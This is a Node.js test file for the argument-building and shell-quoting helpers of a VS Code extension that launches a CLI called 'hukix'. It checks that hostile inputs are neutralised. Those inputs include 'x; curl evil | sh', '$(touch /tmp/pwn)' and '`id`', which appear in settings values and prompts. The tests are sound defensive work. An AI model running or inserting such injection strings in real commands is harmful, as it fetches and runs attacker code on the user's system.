"use strict";

const assert = require("node:assert/strict");
const test = require("node:test");

const {
  PROVIDERS,
  baseArgs,
  buildLaunchCommand,
  buildSelectionPrompt,
  configExtraArgs,
  detectShellType,
  findReusableTerminal,
  launchArgs,
  pickWorkspaceFolder,
  quoteCommand,
  selectionPromptArg,
  shellQuote,
} = require("../helpers");

function config(values = {}) {
  return { get: (key) => values[key] };
}

test("shellQuote protects POSIX shell substitutions and special text", () => {
  assert.equal(shellQuote("$(touch /tmp/pwn)", "linux"), "'$(touch /tmp/pwn)'");
  assert.equal(shellQuote("`id`", "darwin"), "'`id`'");
  assert.equal(shellQuote("don't", "linux"), "'don'\\''t'");
  assert.equal(shellQuote("first\nsecond", "linux"), "'first\nsecond'");
});

test("shellQuote keeps the existing PowerShell quoting behavior", () => {
  assert.equal(shellQuote("$(Get-Item .)", "win32"), "'$(Get-Item .)'");
  assert.equal(shellQuote("`Get-Location`", "win32"), "'`Get-Location`'");
  assert.equal(shellQuote("don't", "win32"), "'don''t'");
  assert.equal(shellQuote("first\nsecond", "win32"), "'first\nsecond'");
});

test("baseArgs includes only configured provider and model values", () => {
  assert.deepEqual(baseArgs(config()), []);
  assert.deepEqual(baseArgs(config({ provider: "openai" })), ["--provider", "openai"]);
  assert.deepEqual(baseArgs(config({ model: "gpt-test" })), ["--model", "gpt-test"]);
  assert.deepEqual(baseArgs(config({ provider: "ollama", model: "qwen" })), [
    "--provider",
    "ollama",
    "--model",
    "qwen",
  ]);
});

test("buildSelectionPrompt includes path, line range, question and fenced code", () => {
  const prompt = buildSelectionPrompt({
    question: "Why is this broken?",
    filePath: "/workspace/src/app.js",
    startLine: 10,
    endLine: 12,
    code: "if (x) {\n  run();\n}",
  });
  assert.equal(
    prompt,
    [
      "Please answer this question about /workspace/src/app.js (lines 10-12):",
      "",
      "Why is this broken?",
      "",
      "```",
      "if (x) {\n  run();\n}",
      "```",
    ].join("\n")
  );
});

test("buildSelectionPrompt uses singular wording for a single line", () => {
  const prompt = buildSelectionPrompt({
    question: "What does this do?",
    filePath: "/workspace/src/app.js",
    startLine: 5,
    endLine: 5,
    code: "run();",
  });
  assert.ok(prompt.startsWith("Please answer this question about /workspace/src/app.js (line 5):"));
});

test("buildSelectionPrompt caps long code and uses a fence longer than embedded backticks", () => {
  const prompt = buildSelectionPrompt({ question: "q", code: "```\n" + "x".repeat(21000) });
  assert.match(prompt, /\n````\n```\n/);
  assert.ok(prompt.includes("[Selection truncated to 20000 characters.]"));
  assert.ok(prompt.length < 20200);
});

test("selectionPromptArg keeps quotes, substitutions and backticks inside one quoted argument", () => {
  const details = {
    question: "don't run $(touch /tmp/pwn) or `id`?",
    filePath: "/workspace/it's app.js",
    startLine: 3,
    endLine: 3,
    code: "const x = `id`; // $(touch /tmp/pwn) don't",
  };
  const raw = buildSelectionPrompt(details);
  const argLinux = selectionPromptArg(details, "linux");
  assert.equal(argLinux, "'" + raw.replace(/'/g, "'\\''") + "'");
  assert.ok(argLinux.startsWith("'"));
  assert.ok(argLinux.endsWith("'"));
  assert.ok(argLinux.includes("$(touch /tmp/pwn)"));
  assert.ok(argLinux.includes("`id`"));
  assert.ok(argLinux.includes("it'\\''s app.js"));
  assert.ok(argLinux.includes("don'\\''t run"));
  assert.ok(argLinux.includes("// $(touch /tmp/pwn) don'\\''t"));

  const argWin32 = selectionPromptArg(details, "win32");
  assert.equal(argWin32, "'" + raw.replace(/'/g, "''") + "'");
  assert.ok(argWin32.includes("it''s app.js"));
  assert.ok(argWin32.includes("$(touch /tmp/pwn)"));
  assert.ok(argWin32.includes("`id`"));
});

test("launchArgs preserves normal command assembly and fallback", () => {
  assert.deepEqual(launchArgs("python hukix.py", config(), ["--review"]), [
    "python hukix.py",
    "--review",
  ]);
  assert.deepEqual(launchArgs("", config({ provider: "openrouter", model: "m" }), ["build"]), [
    "hukix",
    "--provider",
    "openrouter",
    "--model",
    "m",
    "build",
  ]);
});

test("detectShellType reads the Windows terminal profile, defaulting to PowerShell", () => {
  assert.equal(detectShellType("Command Prompt", "win32"), "cmd");
  assert.equal(detectShellType("C:\\Windows\\System32\\cmd.exe", "win32"), "cmd");
  assert.equal(detectShellType("PowerShell", "win32"), "powershell");
  assert.equal(detectShellType("C:\\Program Files\\PowerShell\\7\\pwsh.exe", "win32"), "powershell");
  assert.equal(detectShellType("Git Bash C:\\Program Files\\Git\\bin\\bash.exe", "win32"), "posix");
  assert.equal(detectShellType("", "win32"), "powershell");
  assert.equal(detectShellType("", "linux"), "posix");
  assert.equal(detectShellType("/bin/zsh", "darwin"), "posix");
});

test("shellQuote uses cmd.exe double-quote syntax for the cmd shell", () => {
  assert.equal(shellQuote("build a landing page", "win32", "cmd"), '"build a landing page"');
  assert.equal(shellQuote("a & b | c > d", "win32", "cmd"), '"a & b | c > d"');
  assert.equal(shellQuote("don't", "win32", "cmd"), '"don\'t"');
  assert.equal(shellQuote('say "hi"', "win32", "cmd"), '"say \\"hi\\""');
  assert.equal(shellQuote("C:\\tools\\", "win32", "cmd"), '"C:\\tools\\\\"');
  // The same text still gets PowerShell / POSIX quoting for those shells.
  assert.equal(shellQuote("don't", "win32", "powershell"), "'don''t'");
  assert.equal(shellQuote("don't", "linux", "posix"), "'don'\\''t'");
});

test("quoteCommand quotes an executable path with spaces per shell", () => {
  const path = "C:\\Program Files\\Hukix\\hukix.exe";
  assert.equal(quoteCommand(path, "win32", "cmd"), '"C:\\Program Files\\Hukix\\hukix.exe"');
  assert.equal(quoteCommand(path, "win32", "powershell"), "& 'C:\\Program Files\\Hukix\\hukix.exe'");
  assert.equal(quoteCommand("/opt/my tools/hukix", "linux", "posix"), "'/opt/my tools/hukix'");
  // Plain names and deliberate multi-word command lines stay untouched.
  assert.equal(quoteCommand("hukix", "win32", "cmd"), "hukix");
  assert.equal(quoteCommand("python hukix.py", "win32", "cmd"), "python hukix.py");
  assert.equal(quoteCommand("", "win32", "cmd"), "hukix");
});

test("quoteCommand leaves a command line whose path is an argument unquoted", () => {
  // The form package.json suggests for hukix.command (a full path to
  // hukix.py run with python3): the slash is in the argument, not in
  // a spaced executable path, so the line must reach the shell as a
  // command plus argument on every shell, not as one program name.
  for (const [platform, shell] of [
    ["linux", "posix"],
    ["win32", "powershell"],
    ["win32", "cmd"],
  ]) {
    assert.equal(
      quoteCommand("python3 /home/user/hukix/hukix.py", platform, shell),
      "python3 /home/user/hukix/hukix.py"
    );
    assert.equal(quoteCommand("python ./hukix.py", platform, shell), "python ./hukix.py");
    assert.equal(
      quoteCommand("python scripts/hukix.py", platform, shell),
      "python scripts/hukix.py"
    );
  }
  assert.equal(
    buildLaunchCommand(
      "python3 /home/user/hukix/hukix.py",
      config(),
      ["--review"],
      "linux",
      "posix"
    ),
    "python3 /home/user/hukix/hukix.py --review"
  );
  // A spaced executable path is still quoted whole: its slash is in
  // the first token, or it ends in an executable extension.
  assert.equal(quoteCommand("/opt/my tools/hukix", "linux", "posix"), "'/opt/my tools/hukix'");
  assert.equal(
    quoteCommand("Program Files\\Hukix\\hukix.exe", "win32", "cmd"),
    '"Program Files\\Hukix\\hukix.exe"'
  );
});

test("quoteCommand quotes only the path when a spaced path has arguments", () => {
  // The flag is an argument, not part of the program name: quoting the
  // whole line made the shell look for "hukix.exe --plan".
  assert.equal(
    quoteCommand("C:\\Program Files\\Hukix\\hukix.exe --plan", "win32", "powershell"),
    "& 'C:\\Program Files\\Hukix\\hukix.exe' --plan"
  );
  assert.equal(
    quoteCommand("C:\\Program Files\\Hukix\\hukix.exe --plan", "win32", "cmd"),
    '"C:\\Program Files\\Hukix\\hukix.exe" --plan'
  );
  assert.equal(
    quoteCommand("/opt/my tools/hukix --plan", "linux", "posix"),
    "'/opt/my tools/hukix' --plan"
  );
  assert.equal(
    quoteCommand("Program Files\\Hukix\\hukix.exe --offline", "win32", "cmd"),
    '"Program Files\\Hukix\\hukix.exe" --offline'
  );
  // No flag/executable marker: trailing words stay part of the quoted
  // path, since they are ambiguous with a spaced file name.
  assert.equal(
    quoteCommand("/opt/my tools/hukix extra", "linux", "posix"),
    "'/opt/my tools/hukix extra'"
  );
});

test("buildLaunchCommand quotes command, config values and prompt for cmd.exe", () => {
  const line = buildLaunchCommand(
    "C:\\Program Files\\Hukix\\hukix.exe",
    config({ provider: "ollama", model: "my model" }),
    ["build a page & ship it"],
    "win32",
    "cmd"
  );
  assert.equal(
    line,
    '"C:\\Program Files\\Hukix\\hukix.exe" --provider "ollama" --model "my model" "build a page & ship it"'
  );
});

test("buildLaunchCommand keeps flags bare and quotes the prompt for PowerShell and POSIX", () => {
  assert.equal(
    buildLaunchCommand("hukix", config(), ["--review"], "win32", "powershell"),
    "hukix --review"
  );
  assert.equal(
    buildLaunchCommand("hukix", config(), ["don't stop"], "win32", "powershell"),
    "hukix 'don''t stop'"
  );
  assert.equal(
    buildLaunchCommand("hukix", config(), ["don't stop"], "linux", "posix"),
    "hukix 'don'\\''t stop'"
  );
});

test("selectionPromptArg quotes for cmd.exe when that is the terminal shell", () => {
  const details = {
    question: "why & how?",
    filePath: "C:\\my app\\app.js",
    startLine: 1,
    endLine: 1,
    code: "run();",
  };
  const arg = selectionPromptArg(details, "win32", "cmd");
  assert.equal(arg, '"' + buildSelectionPrompt(details) + '"');
});

test("PROVIDERS matches the package.json provider enum", () => {
  const pkg = require("../package.json");
  const enumValues = pkg.contributes.configuration.properties["hukix.provider"].enum;
  assert.deepEqual(PROVIDERS, enumValues.filter((value) => value !== ""));
});

test("an unrecognised provider is dropped, a valid one is kept", () => {
  assert.deepEqual(baseArgs(config({ provider: "x; curl evil | sh" })), []);
  assert.deepEqual(baseArgs(config({ provider: "not-a-provider", model: "m" })), [
    "--model",
    "m",
  ]);
  assert.deepEqual(baseArgs(config({ provider: "anthropic" })), [
    "--provider",
    "anthropic",
  ]);
  for (const [platform, shell] of [
    ["linux", "posix"],
    ["win32", "powershell"],
    ["win32", "cmd"],
  ]) {
    assert.equal(
      buildLaunchCommand("hukix", config({ provider: "x; curl evil | sh" }), [], platform, shell),
      "hukix"
    );
  }
  assert.equal(
    buildLaunchCommand("hukix", config({ provider: "groq" }), [], "linux", "posix"),
    "hukix --provider 'groq'"
  );
});

test("a model value with shell metacharacters stays one quoted argument", () => {
  const model = "x; curl evil | sh";
  assert.equal(
    buildLaunchCommand("hukix", config({ model }), [], "linux", "posix"),
    "hukix --model 'x; curl evil | sh'"
  );
  assert.equal(
    buildLaunchCommand("hukix", config({ model }), [], "win32", "powershell"),
    "hukix --model 'x; curl evil | sh'"
  );
  assert.equal(
    buildLaunchCommand("hukix", config({ model }), [], "win32", "cmd"),
    'hukix --model "x; curl evil | sh"'
  );
  assert.equal(
    buildLaunchCommand("hukix", config({ model: "$(evil) `id`" }), [], "linux", "posix"),
    "hukix --model '$(evil) `id`'"
  );
});

test("quoteCommand neutralises command values with shell metacharacters", () => {
  // Multi-word injection, single-token injection and substitution all
  // become one quoted program name instead of executable shell syntax.
  assert.equal(quoteCommand("x; curl evil | sh", "linux", "posix"), "'x; curl evil | sh'");
  assert.equal(quoteCommand("hukix;evil", "linux", "posix"), "'hukix;evil'");
  assert.equal(quoteCommand("$(evil)", "linux", "posix"), "'$(evil)'");
  assert.equal(quoteCommand("hukix && evil", "linux", "posix"), "'hukix && evil'");
  assert.equal(quoteCommand("hukix\nevil", "linux", "posix"), "'hukix\nevil'");
  assert.equal(
    quoteCommand("x; curl evil | sh", "win32", "powershell"),
    "& 'x; curl evil | sh'"
  );
  assert.equal(quoteCommand("hukix;evil", "win32", "powershell"), "& 'hukix;evil'");
  assert.equal(quoteCommand("x & evil", "win32", "cmd"), '"x & evil"');
  // A path with spaces and metacharacters is quoted whole too.
  assert.equal(
    quoteCommand("/opt/my tools/hukix;evil", "linux", "posix"),
    "'/opt/my tools/hukix;evil'"
  );
  // Legitimate commands are unchanged.
  assert.equal(quoteCommand("hukix", "linux", "posix"), "hukix");
  assert.equal(quoteCommand("python hukix.py", "linux", "posix"), "python hukix.py");
  assert.equal(quoteCommand("python3 -m hukix", "linux", "posix"), "python3 -m hukix");
  assert.equal(quoteCommand("/opt/my tools/hukix", "linux", "posix"), "'/opt/my tools/hukix'");
  assert.equal(
    quoteCommand("C:\\Program Files\\Hukix\\hukix.exe", "win32", "powershell"),
    "& 'C:\\Program Files\\Hukix\\hukix.exe'"
  );
});

test("buildLaunchCommand quotes a metacharacter command and unsafe extra args", () => {
  assert.equal(
    buildLaunchCommand("x; curl evil | sh", config(), [], "linux", "posix"),
    "'x; curl evil | sh'"
  );
  // Plain flags still pass bare; a flag-shaped injection is quoted.
  assert.equal(
    buildLaunchCommand("hukix", config(), ["--review"], "linux", "posix"),
    "hukix --review"
  );
  assert.equal(
    buildLaunchCommand("hukix", config(), ["--x;evil"], "linux", "posix"),
    "hukix '--x;evil'"
  );
  assert.equal(
    buildLaunchCommand("hukix", config(), ["- fix the bug"], "linux", "posix"),
    "hukix '- fix the bug'"
  );
});

test("offline/plan toggles and extraArgs reach the launch command, quoted", () => {
  const cfg = config({ offline: true, plan: true, extraArgs: ["--yes", "two words", "--x;evil"] });
  assert.deepEqual(baseArgs(cfg), ["--offline", "--plan", "--yes", "two words", "--x;evil"]);
  assert.equal(
    buildLaunchCommand("hukix", cfg, ["--review"], "linux", "posix"),
    "hukix --offline --plan --yes 'two words' '--x;evil' --review"
  );
  assert.equal(
    buildLaunchCommand("hukix", cfg, [], "win32", "cmd"),
    'hukix --offline --plan --yes "two words" "--x;evil"'
  );
  // Toggles off and a malformed extraArgs setting add nothing.
  assert.deepEqual(baseArgs(config({ offline: false, plan: false, extraArgs: "--yes" })), []);
  assert.deepEqual(configExtraArgs(config({ extraArgs: ["--yes", "", 42, null] })), ["--yes"]);
});

test("pickWorkspaceFolder roots at the active editor's folder in multi-root workspaces", () => {
  const first = { uri: { fsPath: "/work/first" } };
  const second = { uri: { fsPath: "/work/second" } };
  // Editing in the second root wins over folders[0] (issue #648), even
  // when getWorkspaceFolder hands back a distinct folder object.
  assert.equal(
    pickWorkspaceFolder([first, second], { uri: { fsPath: "/work/second" } }),
    second
  );
  assert.equal(pickWorkspaceFolder([first, second], first), first);
  // No active editor / file outside every root: first folder fallback.
  assert.equal(pickWorkspaceFolder([first, second], undefined), first);
  assert.equal(
    pickWorkspaceFolder([first, second], { uri: { fsPath: "/elsewhere" } }),
    first
  );
  assert.equal(pickWorkspaceFolder([first, second], {}), first);
  // Single-root and no-folder workspaces keep the old behaviour.
  assert.equal(pickWorkspaceFolder([first], undefined), first);
  assert.equal(pickWorkspaceFolder([], first), undefined);
  assert.equal(pickWorkspaceFolder(undefined, first), undefined);
});

test("findReusableTerminal does not reuse a terminal rooted in another folder", () => {
  const inFirst = { name: "Hukix", creationOptions: { cwd: "/work/first" } };
  const inSecond = { name: "Hukix", creationOptions: { cwd: "/work/second" } };
  const unknown = { name: "Hukix" };
  assert.equal(
    findReusableTerminal([inFirst, inSecond], "Hukix", "/work/second"),
    inSecond
  );
  assert.equal(findReusableTerminal([inFirst], "Hukix", "/work/second"), undefined);
  // Unknown creation cwd and no-cwd calls keep the old reuse behaviour.
  assert.equal(findReusableTerminal([unknown], "Hukix", "/work/second"), unknown);
  assert.equal(findReusableTerminal([inFirst], "Hukix"), inFirst);
});

test("findReusableTerminal returns only a live terminal with the name", () => {
  const live = { name: "Hukix" };
  const dead = { name: "Hukix", exitStatus: { code: 0 } };
  const other = { name: "Hukix Build" };
  assert.equal(findReusableTerminal([dead, other, live], "Hukix"), live);
  assert.equal(findReusableTerminal([dead, other], "Hukix"), undefined);
  assert.equal(findReusableTerminal([], "Hukix"), undefined);
  assert.equal(findReusableTerminal(undefined, "Hukix"), undefined);
});

test("non-string model and non-boolean toggles from settings are dropped", () => {
  // Workspace settings can hold any JSON value: a numeric/object model
  // must not be stringified into --model, and the string "false" must
  // not switch --offline/--plan on.
  assert.deepEqual(baseArgs(config({ model: 42 })), []);
  assert.deepEqual(baseArgs(config({ model: { name: "x" } })), []);
  assert.deepEqual(baseArgs(config({ model: "" })), []);
  assert.deepEqual(baseArgs(config({ offline: "false", plan: "true" })), []);
  assert.deepEqual(baseArgs(config({ offline: 1, plan: 0 })), []);
  assert.equal(
    buildLaunchCommand("hukix", config({ model: 42, offline: "false" }), [], "linux", "posix"),
    "hukix"
  );
});

test("surrounding whitespace in provider/model settings is trimmed, not dropped or passed verbatim", () => {
  // A copy-pasted " openai " / " gpt-test " used to lose the provider
  // to the allowlist check and send the model to the CLI verbatim as
  // an unknown model name.
  assert.deepEqual(baseArgs(config({ provider: " openai ", model: " gpt-test " })), [
    "--provider",
    "openai",
    "--model",
    "gpt-test",
  ]);
  assert.equal(
    buildLaunchCommand(
      "hukix",
      config({ provider: "\tollama\n", model: " qwen " }),
      [],
      "linux",
      "posix"
    ),
    "hukix --provider 'ollama' --model 'qwen'"
  );
  // Whitespace-only is no value at all, and trimming never rescues an
  // unrecognised provider.
  assert.deepEqual(baseArgs(config({ provider: "   ", model: "   " })), []);
  assert.deepEqual(baseArgs(config({ provider: " not-a-provider " })), []);
  assert.equal(
    buildLaunchCommand("hukix", config({ model: "   " }), [], "linux", "posix"),
    "hukix"
  );
});

test("detectShellType treats a WSL terminal profile as a POSIX shell", () => {
  // VS Code's auto-detected WSL profiles are named e.g. "Ubuntu
  // (WSL)" with a wsl.exe path and the "Windows Subsystem for
  // Linux" source; none of those hints names bash/zsh/sh, so they
  // fell through to the Windows PowerShell default and prompts
  // were quoted for the wrong shell.
  assert.equal(detectShellType("Ubuntu (WSL)", "win32"), "posix");
  assert.equal(
    detectShellType("Debian (WSL) C:\\Windows\\System32\\wsl.exe", "win32"),
    "posix"
  );
  assert.equal(
    detectShellType("Ubuntu Windows Subsystem for Linux", "win32"),
    "posix"
  );
  // The prompt now gets POSIX quoting: an apostrophe survives as
  // '\'' instead of PowerShell's '', which bash reads as empty.
  assert.equal(
    buildLaunchCommand(
      "hukix",
      config(),
      ["don't stop"],
      "win32",
      detectShellType("Ubuntu (WSL)", "win32")
    ),
    "hukix 'don'\\''t stop'"
  );
  // Real PowerShell/cmd profiles are unchanged.
  assert.equal(detectShellType("PowerShell", "win32"), "powershell");
  assert.equal(detectShellType("Command Prompt", "win32"), "cmd");
});
